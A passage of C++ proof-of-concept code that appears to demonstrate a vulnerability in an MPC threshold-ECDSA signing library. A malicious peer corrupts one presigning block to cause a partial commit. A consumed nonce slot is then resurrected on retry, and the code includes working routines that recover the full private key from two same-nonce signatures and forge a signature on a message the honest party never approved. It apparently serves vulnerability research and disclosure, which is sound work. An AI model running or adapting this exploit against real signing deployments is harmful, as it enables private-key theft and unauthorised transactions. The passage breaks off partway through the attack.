            throw std::runtime_error("keygen returned an unexpected algorithm/public key size");
        if (first)
        {
            first = false;
            memcpy(pubkey, public_key.data(), pubkey_size);
        }
        else if (memcmp(pubkey, public_key.data(), pubkey_size) != 0)
            throw std::runtime_error("players derived different public keys");
    }
}

// ============================================================================================
//  Helpers
// ============================================================================================
static bool point_equal(const elliptic_curve256_point_t& a, const elliptic_curve256_point_t& b)
{
    return memcmp(a, b, sizeof(elliptic_curve256_point_t)) == 0;
}

static bool scalar_is_zero(const elliptic_curve256_scalar_t& s)
{
    uint8_t acc = 0;
    for (size_t i = 0; i < sizeof(s); ++i)
        acc |= s[i];
    return acc == 0;
}

static std::vector<uint8_t> bn_to_vec(const BIGNUM* bn, size_t len)
{
    std::vector<uint8_t> out(len);
    if (BN_bn2binpad(bn, out.data(), (int)len) <= 0)
        throw std::runtime_error("BN_bn2binpad failed");
    return out;
}

// sum of all parties' key shares modulo the curve order == the additive private key (n-of-n)
static std::vector<uint8_t> sum_shares(const elliptic_curve256_algebra_ctx_t* algebra,
                                       const std::map<uint64_t, setup_persistency>& players, const std::string& key_id)
{
    const uint8_t* order = algebra->order(algebra);
    BN_CTX* ctx = BN_CTX_new();
    BIGNUM* n = BN_bin2bn(order, 32, NULL);
    BIGNUM* acc = BN_new();
    BIGNUM* share = BN_new();
    if (!ctx || !n || !acc || !share)
        throw std::runtime_error("BN allocation failed");
    BN_zero(acc);
    for (auto i = players.begin(); i != players.end(); ++i)
    {
        std::string h = i->second.dump_key(key_id);
        if (h.size() != 64)
            throw std::runtime_error("unexpected share size");
        std::vector<uint8_t> raw(32);
        for (size_t j = 0; j < 32; ++j)
            raw[j] = (uint8_t)std::stoul(h.substr(j * 2, 2), nullptr, 16);
        BN_bin2bn(raw.data(), 32, share);
        BN_mod_add(acc, acc, share, n, ctx);
    }
    std::vector<uint8_t> out = bn_to_vec(acc, 32);
    BN_free(n); BN_free(acc); BN_free(share); BN_CTX_free(ctx);
    return out;
}

// key recovery from two ECDSA signatures that used the SAME nonce k (protocol_version < 8):
//   s_i = eps_i * k * (m_i + r * x)     (make_sig_s_positive may negate s)
//   k   = (eps1*s1 - eps2*s2) / (m1 - m2),   x = (eps1*s1/k - m1) / r
// eps_i in {+1,-1}; the correct combination is selected by requiring x*G == pubkey.
static std::vector<uint8_t> recover_key_same_nonce(const elliptic_curve256_algebra_ctx_t* algebra,
                                                   const elliptic_curve256_scalar_t& m1, const elliptic_curve256_scalar_t& m2,
                                                   const elliptic_curve256_scalar_t& r,
                                                   const elliptic_curve256_scalar_t& s1, const elliptic_curve256_scalar_t& s2,
                                                   const elliptic_curve256_point_t& pubkey)
{
    const uint8_t* order = algebra->order(algebra);
    BN_CTX* ctx = BN_CTX_new();
    BIGNUM* n = BN_bin2bn(order, 32, NULL);
    BIGNUM* Bm1 = BN_bin2bn(m1, 32, NULL);
    BIGNUM* Bm2 = BN_bin2bn(m2, 32, NULL);
    BIGNUM* Br = BN_bin2bn(r, 32, NULL);
    BIGNUM* Bs1 = BN_bin2bn(s1, 32, NULL);
    BIGNUM* Bs2 = BN_bin2bn(s2, 32, NULL);
    BIGNUM* k = BN_new();
    BIGNUM* x = BN_new();
    BIGNUM* denom = BN_new();
    BIGNUM* t = BN_new();
    std::vector<uint8_t> result;
    if (!ctx || !n || !Bm1 || !Bm2 || !Br || !Bs1 || !Bs2 || !k || !x || !denom || !t)
        throw std::runtime_error("BN allocation failed");
    for (int e1 = 1; e1 >= -1; e1 -= 2)
    {
        for (int e2 = 1; e2 >= -1; e2 -= 2)
        {
            // denom = e1*s1 - e2*s2
            BN_copy(denom, Bs1);
            if (e1 < 0 && !BN_mod_sub(denom, n, Bs1, n, ctx)) continue;
            BN_copy(t, Bs2);
            if (e2 < 0 && !BN_mod_sub(t, n, Bs2, n, ctx)) continue;
            if (!BN_mod_sub(denom, denom, t, n, ctx)) continue;
            BIGNUM* inv = BN_mod_inverse(NULL, denom, n, ctx);
            if (!inv) continue;
            // k = (s1' - s2') / (m1 - m2)
            if (!BN_mod_sub(t, Bm1, Bm2, n, ctx)) { BN_free(inv); continue; }
            BIGNUM* dm_inv = BN_mod_inverse(NULL, t, n, ctx);
            if (!dm_inv) { BN_free(inv); continue; }
            if (!BN_mod_mul(k, denom, dm_inv, n, ctx)) { BN_free(inv); BN_free(dm_inv); continue; }
            BN_free(dm_inv);
            BN_free(inv);
            // x = (e1*s1/k - m1) / r
            inv = BN_mod_inverse(NULL, k, n, ctx);
            if (!inv) continue;
            BIGNUM* num = BN_new();
            BIGNUM* e1s1 = BN_new();
            if (!num || !e1s1) throw std::runtime_error("BN allocation failed");
            BN_copy(e1s1, Bs1);
            if (e1 < 0 && !BN_mod_sub(e1s1, n, Bs1, n, ctx)) { BN_free(inv); BN_free(num); BN_free(e1s1); continue; }
            if (!BN_mod_mul(num, e1s1, inv, n, ctx)) { BN_free(inv); BN_free(num); BN_free(e1s1); continue; }
            BN_free(inv);
            if (!BN_mod_sub(num, num, Bm1, n, ctx)) { BN_free(num); BN_free(e1s1); continue; }
            BIGNUM* rinv = BN_mod_inverse(NULL, Br, n, ctx);
            if (!rinv) { BN_free(num); BN_free(e1s1); continue; }
            if (!BN_mod_mul(x, num, rinv, n, ctx)) { BN_free(rinv); BN_free(num); BN_free(e1s1); continue; }
            BN_free(rinv); BN_free(num); BN_free(e1s1);

            // check x*G == pubkey
            std::vector<uint8_t> xraw = bn_to_vec(x, 32);
            elliptic_curve256_scalar_t xs;
            memcpy(xs, xraw.data(), 32);
            elliptic_curve256_point_t pub;
            if (algebra->generator_mul(algebra, &pub, &xs) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS && point_equal(pub, pubkey))
            {
                result = xraw;
                e1 = -3;  // break both loops
                break;
            }
        }
    }
    BN_free(n); BN_free(Bm1); BN_free(Bm2); BN_free(Br); BN_free(Bs1); BN_free(Bs2);
    BN_free(k); BN_free(x); BN_free(denom); BN_free(t); BN_CTX_free(ctx);
    return result;
}

// key recovery when R is randomised per message (protocol_version >= MPC_RAND_R_VERSION):
//   ecdsa_sign computes hram_i = SHA256(R || pubkey || msg_i), uses R'_i = hram_i * R, r_i = x(R'_i)
//   and s_i = eps_i * hram_i^-1 * k * (m_i + r_i * x), with the SAME k and R for both signatures.
//   => eps1*s1*hram1*(m2 + r2*x) = eps2*s2*hram2*(m1 + r1*x)
//   => x = (eps2*s2*hram2*m1 - eps1*s1*hram1*m2) / (eps1*s1*hram1*r2 - eps2*s2*hram2*r1)
static std::vector<uint8_t> recover_key_random_r(const elliptic_curve256_algebra_ctx_t* algebra,
                                                 const elliptic_curve256_point_t& R,
                                                 const elliptic_curve256_point_t& pubkey,
                                                 const elliptic_curve256_scalar_t& m1, const elliptic_curve256_scalar_t& m2,
                                                 const elliptic_curve256_scalar_t& r1, const elliptic_curve256_scalar_t& r2,
                                                 const elliptic_curve256_scalar_t& s1, const elliptic_curve256_scalar_t& s2)
{
    const uint8_t* order = algebra->order(algebra);
    BN_CTX* ctx = BN_CTX_new();
    BIGNUM* n = BN_bin2bn(order, 32, NULL);
    BIGNUM* Bm1 = BN_bin2bn(m1, 32, NULL);
    BIGNUM* Bm2 = BN_bin2bn(m2, 32, NULL);
    BIGNUM* Br1 = BN_bin2bn(r1, 32, NULL);
    BIGNUM* Br2 = BN_bin2bn(r2, 32, NULL);
    BIGNUM* Bs1 = BN_bin2bn(s1, 32, NULL);
    BIGNUM* Bs2 = BN_bin2bn(s2, 32, NULL);
    BIGNUM* h1 = BN_new();
    BIGNUM* h2 = BN_new();
    BIGNUM* num = BN_new();
    BIGNUM* den = BN_new();
    BIGNUM* t = BN_new();
    BIGNUM* x = BN_new();
    std::vector<uint8_t> result;
    if (!ctx || !n || !Bm1 || !Bm2 || !Br1 || !Br2 || !Bs1 || !Bs2 || !h1 || !h2 || !num || !den || !t || !x)
        throw std::runtime_error("BN allocation failed");

    // hram_i = SHA256(R || pubkey || msg_i)   (exactly what ecdsa_sign hashes)
    auto hash_hram = [&](const elliptic_curve256_scalar_t& msg, BIGNUM* out) {
        SHA256_CTX hc;
        SHA256_Init(&hc);
        SHA256_Update(&hc, R, sizeof(elliptic_curve256_point_t));
        SHA256_Update(&hc, pubkey, sizeof(elliptic_curve256_point_t));
        SHA256_Update(&hc, msg, sizeof(elliptic_curve256_scalar_t));
        uint8_t digest[32];
        SHA256_Final(digest, &hc);
        BN_bin2bn(digest, sizeof(digest), out);
    };
    hash_hram(m1, h1);
    hash_hram(m2, h2);

    for (int e1 = 1; e1 >= -1; e1 -= 2)
    {
        for (int e2 = 1; e2 >= -1; e2 -= 2)
        {
            BIGNUM* es1h1 = BN_new();   // eps1*s1*hram1
            BIGNUM* es2h2 = BN_new();   // eps2*s2*hram2
            if (!es1h1 || !es2h2) throw std::runtime_error("BN allocation failed");
            BN_copy(es1h1, Bs1);
            if (e1 < 0 && !BN_mod_sub(es1h1, n, Bs1, n, ctx)) { BN_free(es1h1); BN_free(es2h2); continue; }
            if (!BN_mod_mul(es1h1, es1h1, h1, n, ctx)) { BN_free(es1h1); BN_free(es2h2); continue; }
            BN_copy(es2h2, Bs2);
            if (e2 < 0 && !BN_mod_sub(es2h2, n, Bs2, n, ctx)) { BN_free(es1h1); BN_free(es2h2); continue; }
            if (!BN_mod_mul(es2h2, es2h2, h2, n, ctx)) { BN_free(es1h1); BN_free(es2h2); continue; }

            // num = es2h2*m1 - es1h1*m2
            if (!BN_mod_mul(num, es2h2, Bm1, n, ctx) || !BN_mod_mul(t, es1h1, Bm2, n, ctx)) { BN_free(es1h1); BN_free(es2h2); continue; }
            if (!BN_mod_sub(num, num, t, n, ctx)) { BN_free(es1h1); BN_free(es2h2); continue; }
            // den = es1h1*r2 - es2h2*r1
            if (!BN_mod_mul(den, es1h1, Br2, n, ctx) || !BN_mod_mul(t, es2h2, Br1, n, ctx)) { BN_free(es1h1); BN_free(es2h2); continue; }
            if (!BN_mod_sub(den, den, t, n, ctx)) { BN_free(es1h1); BN_free(es2h2); continue; }

            BIGNUM* inv = BN_mod_inverse(NULL, den, n, ctx);
            if (!inv) { BN_free(es1h1); BN_free(es2h2); continue; }
            if (!BN_mod_mul(x, num, inv, n, ctx)) { BN_free(inv); BN_free(es1h1); BN_free(es2h2); continue; }
            BN_free(inv); BN_free(es1h1); BN_free(es2h2);

            std::vector<uint8_t> xraw = bn_to_vec(x, 32);
            elliptic_curve256_scalar_t xs;
            memcpy(xs, xraw.data(), 32);
            elliptic_curve256_point_t pub;
            if (algebra->generator_mul(algebra, &pub, &xs) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS && point_equal(pub, pubkey))
            {
                result = xraw;
                e1 = -3;
                break;
            }
        }
    }
    BN_free(n); BN_free(Bm1); BN_free(Bm2); BN_free(Br1); BN_free(Br2); BN_free(Bs1); BN_free(Bs2);
    BN_free(h1); BN_free(h2); BN_free(num); BN_free(den); BN_free(t); BN_free(x); BN_CTX_free(ctx);
    return result;
}

// ============================================================================================
//  Preprocessing driver (same call sequence as test/cosigner/ecdsa_offline_test.cpp
//  ecdsa_preprocess(), without the test-only repeat-rejection assertions).
// ============================================================================================
struct preprocessing_result
{
    std::string request_id;
    uint32_t start_index = 0;
    uint32_t count = 0;
    std::map<uint64_t, std::vector<cmp_mta_deltas>> deltas;
};

static preprocessing_result run_preprocessing(std::map<uint64_t, std::unique_ptr<offline_siging_info>>& services,
                                              const std::string& key_id, uint32_t start, uint32_t count, uint32_t total)
{
    preprocessing_result out;
    out.request_id = random_id();
    out.start_index = start;
    out.count = count;

    std::set<uint64_t> players_ids;
    for (auto i = services.begin(); i != services.end(); ++i)
        players_ids.insert(i->first);

    std::map<uint64_t, std::vector<cmp_mta_request>> mta_requests;
    for (auto i = services.begin(); i != services.end(); ++i)
        i->second->signing_service.start_ecdsa_signature_preprocessing(TENANT_ID, key_id, out.request_id, start, count, total, players_ids, mta_requests[i->first]);

    std::map<uint64_t, cmp_mta_responses> mta_responses;
    for (auto i = services.begin(); i != services.end(); ++i)
        i->second->signing_service.offline_mta_response(out.request_id, mta_requests, MPC_PROTOCOL_VERSION, mta_responses[i->first]);

    // offline_mta_verify() consumes the responses (decrypts and clears them), exactly as the
    // repository's own test accounts for by restoring a saved copy before each call.
    auto mta_responses_saved = mta_responses;
    for (auto i = services.begin(); i != services.end(); ++i)
    {
        mta_responses = mta_responses_saved;
        i->second->signing_service.offline_mta_verify(out.request_id, mta_responses, out.deltas[i->first]);
    }
    return out;
}

static std::map<uint64_t, std::vector<cmp_mta_deltas>> deltas_for_peer(
    const preprocessing_result& pre, uint64_t peer, bool corrupt_block_one)
{
    std::map<uint64_t, std::vector<cmp_mta_deltas>> m;
    m[peer] = pre.deltas.at(peer);
    if (corrupt_block_one)
    {
        // Authentic delta/DELTA/proof from the malicious peer, except block 1: flip the encoded
        // DELTA point. calc_R() verifies the DDH proof against that point, so block 1 makes
        // store_presigning_data() throw -- after block 0 has already been published.
        m[peer][1].DELTA.data[0] ^= 0x01;
    }
    return m;
}

struct signing_pair
{
    elliptic_curve256_scalar_t msg;
    recoverable_signature sig;
};

// everyone signs one block with preprocessed_data_index = index, then the normal offline
// completion is run on A; returns the valid ECDSA signature.
static signing_pair sign_and_complete(std::map<uint64_t, std::unique_ptr<offline_siging_info>>& services,
                                      const std::string& key_id, cosigner_sign_algorithm type, uint64_t index,
                                      int protocol_version)
{
    signing_pair out;
    random_message(out.msg);
    std::string txid = random_id();

    std::set<uint64_t> players_ids;
    std::set<std::string> players_str;
    for (auto i = services.begin(); i != services.end(); ++i)
    {
        players_ids.insert(i->first);
        players_str.insert(std::to_string(i->first));
    }

    signing_data data;
    memset(data.chaincode, 0, sizeof(data.chaincode));
    signing_block_data block;
    block.data.assign(out.msg, out.msg + sizeof(out.msg));
    block.path.clear();                 // empty path => derived key == master key, derivation delta == 0
    data.blocks.push_back(block);

    std::map<uint64_t, std::vector<recoverable_signature>> partial_sigs;
    for (auto i = services.begin(); i != services.end(); ++i)
        i->second->signing_service.ecdsa_sign(key_id, txid, data, "", players_str, players_ids, index, protocol_version, partial_sigs[i->first]);

    std::vector<recoverable_signature> sigs;
    services.at(HONEST_A)->signing_service.ecdsa_offline_signature(key_id, txid, type, partial_sigs, sigs);
    if (sigs.size() != 1)
        throw std::runtime_error("unexpected signature count");
    out.sig = sigs[0];
    return out;
}

static bool verify_signature(const elliptic_curve256_algebra_ctx_t* algebra, const elliptic_curve256_point_t& pubkey,
                             const elliptic_curve256_scalar_t& msg, const recoverable_signature& sig)
{
    return GFp_curve_algebra_verify_signature((GFp_curve_algebra_ctx_t*)algebra->ctx, &pubkey, &msg, &sig.r, &sig.s) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS;
}

// ============================================================================================
//  OpenSSL verifier (independent of mpc-lib) for secp256k1 / secp256r1
// ============================================================================================
static int openssl_curve_nid(cosigner_sign_algorithm type)
{
    switch (type)
    {
        case ECDSA_SECP256K1: return NID_secp256k1;
        case ECDSA_SECP256R1: return NID_X9_62_prime256v1;
        default: return 0;
    }
}

// OpenSSL group for any of the three curves: secp256k1 / secp256r1 by nid, stark from the same
// public parameters the library uses (src/common/crypto/GFp_curve_algebra/GFp_curve_algebra.c).
// That lets OpenSSL check signatures on all three curves, stark included.
static EC_GROUP* openssl_group(cosigner_sign_algorithm type)
{
    const int nid = openssl_curve_nid(type);
    if (nid)
        return EC_GROUP_new_by_curve_name(nid);
    if (type != ECDSA_STARK)
        return NULL;

    // Exact byte arrays from src/common/crypto/GFp_curve_algebra/GFp_curve_algebra.c
    static const uint8_t STARK_FIELD[32] = {0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xb7, 0x81, 0x12, 0x6d, 0xca, 0xe7, 0xb2, 0x32, 0x1e, 0x66, 0xa2, 0x41, 0xad, 0xc6, 0x4d, 0x2f};
    static const uint8_t STARK_P[32]     = {0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x11, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01};
    static const uint8_t STARK_B[32]     = {0x06, 0xf2, 0x14, 0x13, 0xef, 0xbe, 0x40, 0xde, 0x15, 0x0e, 0x59, 0x6d, 0x72, 0xf7, 0xa8, 0xc5, 0x60, 0x9a, 0xd2, 0x6c, 0x15, 0xc9, 0x15, 0xc1, 0xf4, 0xcd, 0xfc, 0xb9, 0x9c, 0xee, 0x9e, 0x89};
    static const uint8_t STARK_GX[32]    = {0x01, 0xef, 0x15, 0xc1, 0x85, 0x99, 0x97, 0x1b, 0x7b, 0xec, 0xed, 0x41, 0x5a, 0x40, 0xf0, 0xc7, 0xde, 0xac, 0xfd, 0x9b, 0x0d, 0x18, 0x19, 0xe0, 0x3d, 0x72, 0x3d, 0x8b, 0xc9, 0x43, 0xcf, 0xca};
    static const uint8_t STARK_GY[32]    = {0x00, 0x56, 0x68, 0x06, 0x0a, 0xa4, 0x97, 0x30, 0xb7, 0xbe, 0x48, 0x01, 0xdf, 0x46, 0xec, 0x62, 0xde, 0x53, 0xec, 0xd1, 0x1a, 0xbe, 0x43, 0xa3, 0x28, 0x73, 0x00, 0x0c, 0x36, 0xe8, 0xdc, 0x1f};

    BN_CTX* ctx = BN_CTX_new();
    BIGNUM* p = BN_bin2bn(STARK_P, sizeof(STARK_P), NULL);
    BIGNUM* b = BN_bin2bn(STARK_B, sizeof(STARK_B), NULL);
    BIGNUM* gx = BN_bin2bn(STARK_GX, sizeof(STARK_GX), NULL);
    BIGNUM* gy = BN_bin2bn(STARK_GY, sizeof(STARK_GY), NULL);
    BIGNUM* order = BN_bin2bn(STARK_FIELD, sizeof(STARK_FIELD), NULL);
    EC_GROUP* group = NULL;
    EC_POINT* gen = NULL;
    if (ctx && p && b && gx && gy && order)
    {
        group = EC_GROUP_new_curve_GFp(p, BN_value_one(), b, ctx);
        if (group)
        {
            gen = EC_POINT_new(group);
            if (!gen || EC_POINT_set_affine_coordinates_GFp(group, gen, gx, gy, ctx) != 1 ||
                EC_GROUP_set_generator(group, gen, order, BN_value_one()) != 1)
            {
                EC_GROUP_free(group);
                group = NULL;
            }
        }
    }
    EC_POINT_free(gen);
    BN_free(p); BN_free(b); BN_free(gx); BN_free(gy); BN_free(order);
    BN_CTX_free(ctx);
    return group;
}

static bool openssl_verify_group(EC_GROUP* group, const elliptic_curve256_point_t& pubkey,
                                 const elliptic_curve256_scalar_t& msg, const recoverable_signature& sig)
{
    if (!group)
        return false;
    EC_KEY* key = EC_KEY_new();
    BN_CTX* bn_ctx = BN_CTX_new();
    bool ok = false;
    if (!key || !bn_ctx)
        goto cleanup;
    if (EC_KEY_set_group(key, group) != 1)
        goto cleanup;
    {
        const EC_GROUP* g = EC_KEY_get0_group(key);
        EC_POINT* point = EC_POINT_new(g);
        if (!point)
            goto cleanup;
        if (EC_POINT_oct2point(g, point, pubkey, sizeof(elliptic_curve256_point_t), bn_ctx) == 1 &&
            EC_KEY_set_public_key(key, point) == 1)
        {
            ECDSA_SIG* esig = ECDSA_SIG_new();
            if (esig)
            {
                BIGNUM* r = BN_bin2bn(sig.r, sizeof(elliptic_curve256_scalar_t), NULL);
                BIGNUM* s = BN_bin2bn(sig.s, sizeof(elliptic_curve256_scalar_t), NULL);
                if (r && s && ECDSA_SIG_set0(esig, r, s) == 1)
                {
                    ok = ECDSA_do_verify(msg, sizeof(elliptic_curve256_scalar_t), esig, key) == 1;
                }
                else
                {
                    BN_free(r);
                    BN_free(s);
                }
                ECDSA_SIG_free(esig);
            }
        }
        EC_POINT_free(point);
    }
cleanup:
    EC_KEY_free(key);
    BN_CTX_free(bn_ctx);
    return ok;
}

static bool openssl_verify(const elliptic_curve256_point_t& pubkey, const elliptic_curve256_scalar_t& msg,
                           const recoverable_signature& sig, int nid)
{
    if (!nid)
        return false;
    EC_GROUP* group = EC_GROUP_new_by_curve_name(nid);
    const bool ok = openssl_verify_group(group, pubkey, msg, sig);
    EC_GROUP_free(group);
    return ok;
}

// ============================================================================================
//  Third message: sign offline with the RECOVERED private key and check the result with
//  OpenSSL's ECDSA_do_verify. The attack needed no honest party involvement after the two
//  signatures; this just makes the rogue-signature impact explicit.
// ============================================================================================
static bool forge_and_verify(const elliptic_curve256_algebra_ctx_t* algebra, cosigner_sign_algorithm type,
                             const std::vector<uint8_t>& recovered,
                             const elliptic_curve256_point_t& pubkey, const char* tag)
{
    if (recovered.size() != sizeof(elliptic_curve256_scalar_t))
        return false;
    EC_GROUP* group = openssl_group(type);
    BN_CTX* ctx = BN_CTX_new();
    bool ok = false;
    if (!group || !ctx)
        goto cleanup;
    {
        const BIGNUM* order = EC_GROUP_get0_order(group);
        BIGNUM* x = BN_bin2bn(recovered.data(), (int)recovered.size(), NULL);
        BIGNUM* z = NULL;
        BIGNUM* k = BN_new();
        BIGNUM* r = BN_new();
        BIGNUM* s = BN_new();
        BIGNUM* t = BN_new();
        BIGNUM* kinv = BN_new();
        EC_POINT* R = EC_POINT_new(group);
        unsigned char digest[32];
        recoverable_signature rs;
        bool lib_ok = false;                       // declared before the gotos below
        const int bits = EC_GROUP_order_bits(group);
        if (!x || !k || !r || !s || !t || !kinv || !R)
        {
            BN_free(x); BN_free(k); BN_free(r); BN_free(s); BN_free(t); BN_free(kinv); EC_POINT_free(R);
            goto cleanup;
        }
        SHA256((const uint8_t*)tag, strlen(tag), digest);              // the message the honest party never approved
        z = BN_bin2bn(digest, sizeof(digest), NULL);
        for (;;)
        {
            do { if (BN_rand_range(k, order) != 1) goto inner_cleanup; } while (BN_is_zero(k));
            if (EC_POINT_mul(group, R, k, NULL, NULL, ctx) != 1) goto inner_cleanup;
            if (EC_POINT_get_affine_coordinates_GFp(group, R, t, NULL, ctx) != 1) goto inner_cleanup;
            if (BN_nnmod(r, t, order, ctx) != 1 || BN_is_zero(r)) continue;
            if (BN_mod_mul(t, r, x, order, ctx) != 1) goto inner_cleanup;
            if (BN_mod_add(t, z, t, order, ctx) != 1) goto inner_cleanup;
            if (BN_mod_inverse(kinv, k, order, ctx) == NULL) goto inner_cleanup;
            if (BN_mod_mul(s, kinv, t, order, ctx) != 1 || BN_is_zero(s)) continue;
            if (BN_lshift1(t, s) != 1) goto inner_cleanup;
            if (BN_cmp(t, order) >= 0 && BN_sub(s, order, s) != 1) goto inner_cleanup;   // low-s, as the library requires
            break;
        }
        BN_bn2binpad(r, rs.r, sizeof(rs.r));
        BN_bn2binpad(s, rs.s, sizeof(rs.s));
        note("third message \"%s\" signed with the recovered key: r=%s s=%s", tag,
             hexstr(rs.r, sizeof(rs.r)).c_str(), hexstr(rs.s, sizeof(rs.s)).c_str());
        // mpc-lib's verifier is the one a deployment uses; it reduces the 32-byte digest mod q.
        lib_ok = GFp_curve_algebra_verify_signature((GFp_curve_algebra_ctx_t*)algebra->ctx, &pubkey,
                                                    (const elliptic_curve256_scalar_t*)digest, &rs.r, &rs.s)
                 == ELLIPTIC_CURVE_ALGEBRA_SUCCESS;
        // OpenSSL's ECDSA applies bits2int: for an order shorter than 256 bits it computes
        // digest >> (256 - bits), which is a different value than digest mod q. The two
        // conventions only agree for a 256-bit order, so that is where OpenSSL is used as the
        // independent verifier. (The signed message is still what this check reports.)
        if (bits == 256)
            ok = lib_ok && openssl_verify_group(group, pubkey, *(const elliptic_curve256_scalar_t*)digest, rs);
        else
        {
            note("stark order is %d bits: OpenSSL's ECDSA computes digest >> %d (bits2int) while the library computes"
                 " digest mod q, so OpenSSL cannot check this signature; mpc-lib's verifier says %s",
                 bits, 256 - bits, lib_ok ? "VALID" : "INVALID");
            ok = lib_ok;
        }
inner_cleanup:
        BN_free(x); BN_free(z); BN_free(k); BN_free(r); BN_free(s); BN_free(t); BN_free(kinv);
        EC_POINT_free(R);
    }
cleanup:
    EC_GROUP_free(group);
    BN_CTX_free(ctx);
    return ok;
}

// ============================================================================================
//  Attack batch: reproduces the non-atomic partial commit and the slot resurrection.
// ============================================================================================
static void run_attack(std::map<uint64_t, std::unique_ptr<offline_siging_info>>& services,
                       const elliptic_curve256_algebra_ctx_t* algebra, const std::string& key_id,
                       cosigner_sign_algorithm type, const elliptic_curve256_point_t& pubkey,
                       const std::vector<uint8_t>& real_private_key, const std::string& share_a,
                       const std::string& share_b, uint32_t start, uint32_t total,
                       int signing_protocol_version, const char* label)
{
    printf("\n----------------------------------------------------------------------------------------------\n");
    printf(" %s: batch of 2 presignings at pool index %u, signing protocol_version %d\n", label, start, signing_protocol_version);
    printf("----------------------------------------------------------------------------------------------\n");

    preprocessing_result pre = run_preprocessing(services, key_id, start, 2, total);
    note("request_id = %s", pre.request_id.c_str());

    // ---- B (malicious peer) stores its own batch honestly; B's pool is fully populated ----
    std::string key_id_b;
    services.at(MALICIOUS_B)->signing_service.store_presigning_data(
        pre.request_id, deltas_for_peer(pre, HONEST_A, false), key_id_b);
    ck(key_id_b == key_id, "B stored its own presigning batch (slots %u,%u live in B's pool)", start, start + 1);

    // the malicious peer keeps a copy of its own presigning tuple (attacker-side, not the bug)
    cmp_signature_preprocessed_data b_slot_copy =
        services.at(MALICIOUS_B)->persistency.peek_presigning_slot(key_id, start);

    // ---- A's first store attempt: block 0 honest, block 1 has a corrupted DELTA point ----
    note("malicious B sends block 0 honest and block 1 with a corrupted DELTA point");
    std::string key_id_a;
    bool threw = false;
    cosigner_exception::exception_code code = cosigner_exception::GENERIC_ERROR;
    std::string what;
    try
    {
        services.at(HONEST_A)->signing_service.store_presigning_data(
            pre.request_id, deltas_for_peer(pre, MALICIOUS_B, true), key_id_a);
    }
    catch (const cosigner_exception& e)
    {
        threw = true;
        code = e.error_code();
        what = e.what();
    }
    ck(threw, "A.store_presigning_data() threw on block 1 (partial commit): code=%d \"%s\"", (int)code, what.c_str());
    if (!threw)
    {
        ck(false, "the attack precondition (mid-batch rejection) did not happen; aborting this batch");
        return;
    }

    // ---- evidence: block 0 was published, block 1 was not, temporary data is still alive ----
    preprocessing_persistency& a_pers = services.at(HONEST_A)->persistency;
    bool slot0_live = a_pers.has_presigning_slot(key_id, start);
    bool slot1_live = a_pers.has_presigning_slot(key_id, start + 1);
    bool temp_meta = a_pers.has_temporary_metadata(pre.request_id);
    bool temp0 = a_pers.has_temporary_data(pre.request_id, start);
    bool temp1 = a_pers.has_temporary_data(pre.request_id, start + 1);
    ck(slot0_live && !slot1_live, "partial commit: A's slot %u is LIVE, slot %u is not published", start, start + 1);
    ck(temp_meta && temp0 && temp1,
       "temporary preprocessing data for request survives the throw (metadata=%d, block0=%d, block1=%d)",
       (int)temp_meta, (int)temp0, (int)temp1);

    cmp_signature_preprocessed_data first_publish = a_pers.peek_presigning_slot(key_id, start);
    note("slot %u after the partial commit: k=%s", start, hexstr(first_publish.k.data, sizeof(first_publish.k.data)).c_str());
    note("slot %u after the partial commit: R=%s", start, hexstr(first_publish.R.data, sizeof(first_publish.R.data)).c_str());
    ck(point_equal(first_publish.R.data, b_slot_copy.R.data),
       "A's published R equals B's own presigning R (the malicious peer knows R independently of A's store)");

    // A live slot must not be writable again (single-use pool). Probe with the identical value, so
    // nothing changes even if a store were to accept it.
    const bool occupied_write_rejected = !a_pers.try_store_presigning_slot(key_id, start, first_publish);
    ck(occupied_write_rejected,
       "A's store rejects a write into the OCCUPIED slot %u (strict single-use pool; the attack needs no overwrite)", start);

    // ---- A signs msg_1 from the published slot: the slot is consumed ----
    signing_pair first_sig = sign_and_complete(services, key_id, type, start, signing_protocol_version);
    ck(verify_signature(algebra, pubkey, first_sig.msg, first_sig.sig),
       "first signature on msg_1 verifies under the keygen public key (r=%s)",
       hexstr(first_sig.sig.r, sizeof(first_sig.sig.r)).c_str());
    if (EC_GROUP* og = openssl_group(type))
    {
        if (EC_GROUP_order_bits(og) == 256)
            ck(openssl_verify_group(og, pubkey, first_sig.msg, first_sig.sig), "first signature verifies with OpenSSL too");
        else
            note("OpenSSL's ECDSA truncates a 32-byte digest to %d bits (bits2int) while the library uses the full value mod q;"
                 " for %s the OpenSSL check would compare different values, so it is not applied to these signatures",
                 EC_GROUP_order_bits(og), label);
        EC_GROUP_free(og);
    }
    ck(!a_pers.has_presigning_slot(key_id, start), "A's slot %u is consumed by signing msg_1", start);

    // ---- malicious peer resends the SAME request with honest deltas ----
    std::string key_id_retry;
    bool retry_ok = false;
    try
    {
        services.at(HONEST_A)->signing_service.store_presigning_data(
            pre.request_id, deltas_for_peer(pre, MALICIOUS_B, false), key_id_retry);
        retry_ok = true;
    }
    catch (const std::exception& e)
    {
        note("retry threw: %s", e.what());
    }
    ck(retry_ok && key_id_retry == key_id, "A.store_presigning_data() on the SAME request_id succeeds on retry");
    ck(a_pers.has_presigning_slot(key_id, start), "A's consumed slot %u was RESURRECTED from the undeleted temporary data", start);
    ck(!a_pers.has_temporary_metadata(pre.request_id) && !a_pers.has_temporary_data(pre.request_id, start),
       "the retry finally deletes the temporary data (only after both blocks were published)");

    cmp_signature_preprocessed_data resurrected = a_pers.peek_presigning_slot(key_id, start);
    ck(memcmp(resurrected.k.data, first_publish.k.data, sizeof(first_publish.k.data)) == 0,
       "resurrected slot carries the identical nonce share k");
    ck(memcmp(resurrected.R.data, first_publish.R.data, sizeof(first_publish.R.data)) == 0,
       "resurrected slot carries the identical R");

    // ---- malicious peer reuses its own tuple; A signs msg_2 from the resurrected slot ----
    note("malicious B replays its own presigning tuple (B owns that secret; not a library bug)");
    services.at(MALICIOUS_B)->persistency.restore_presigning_slot_for_attacker(key_id, start, b_slot_copy);
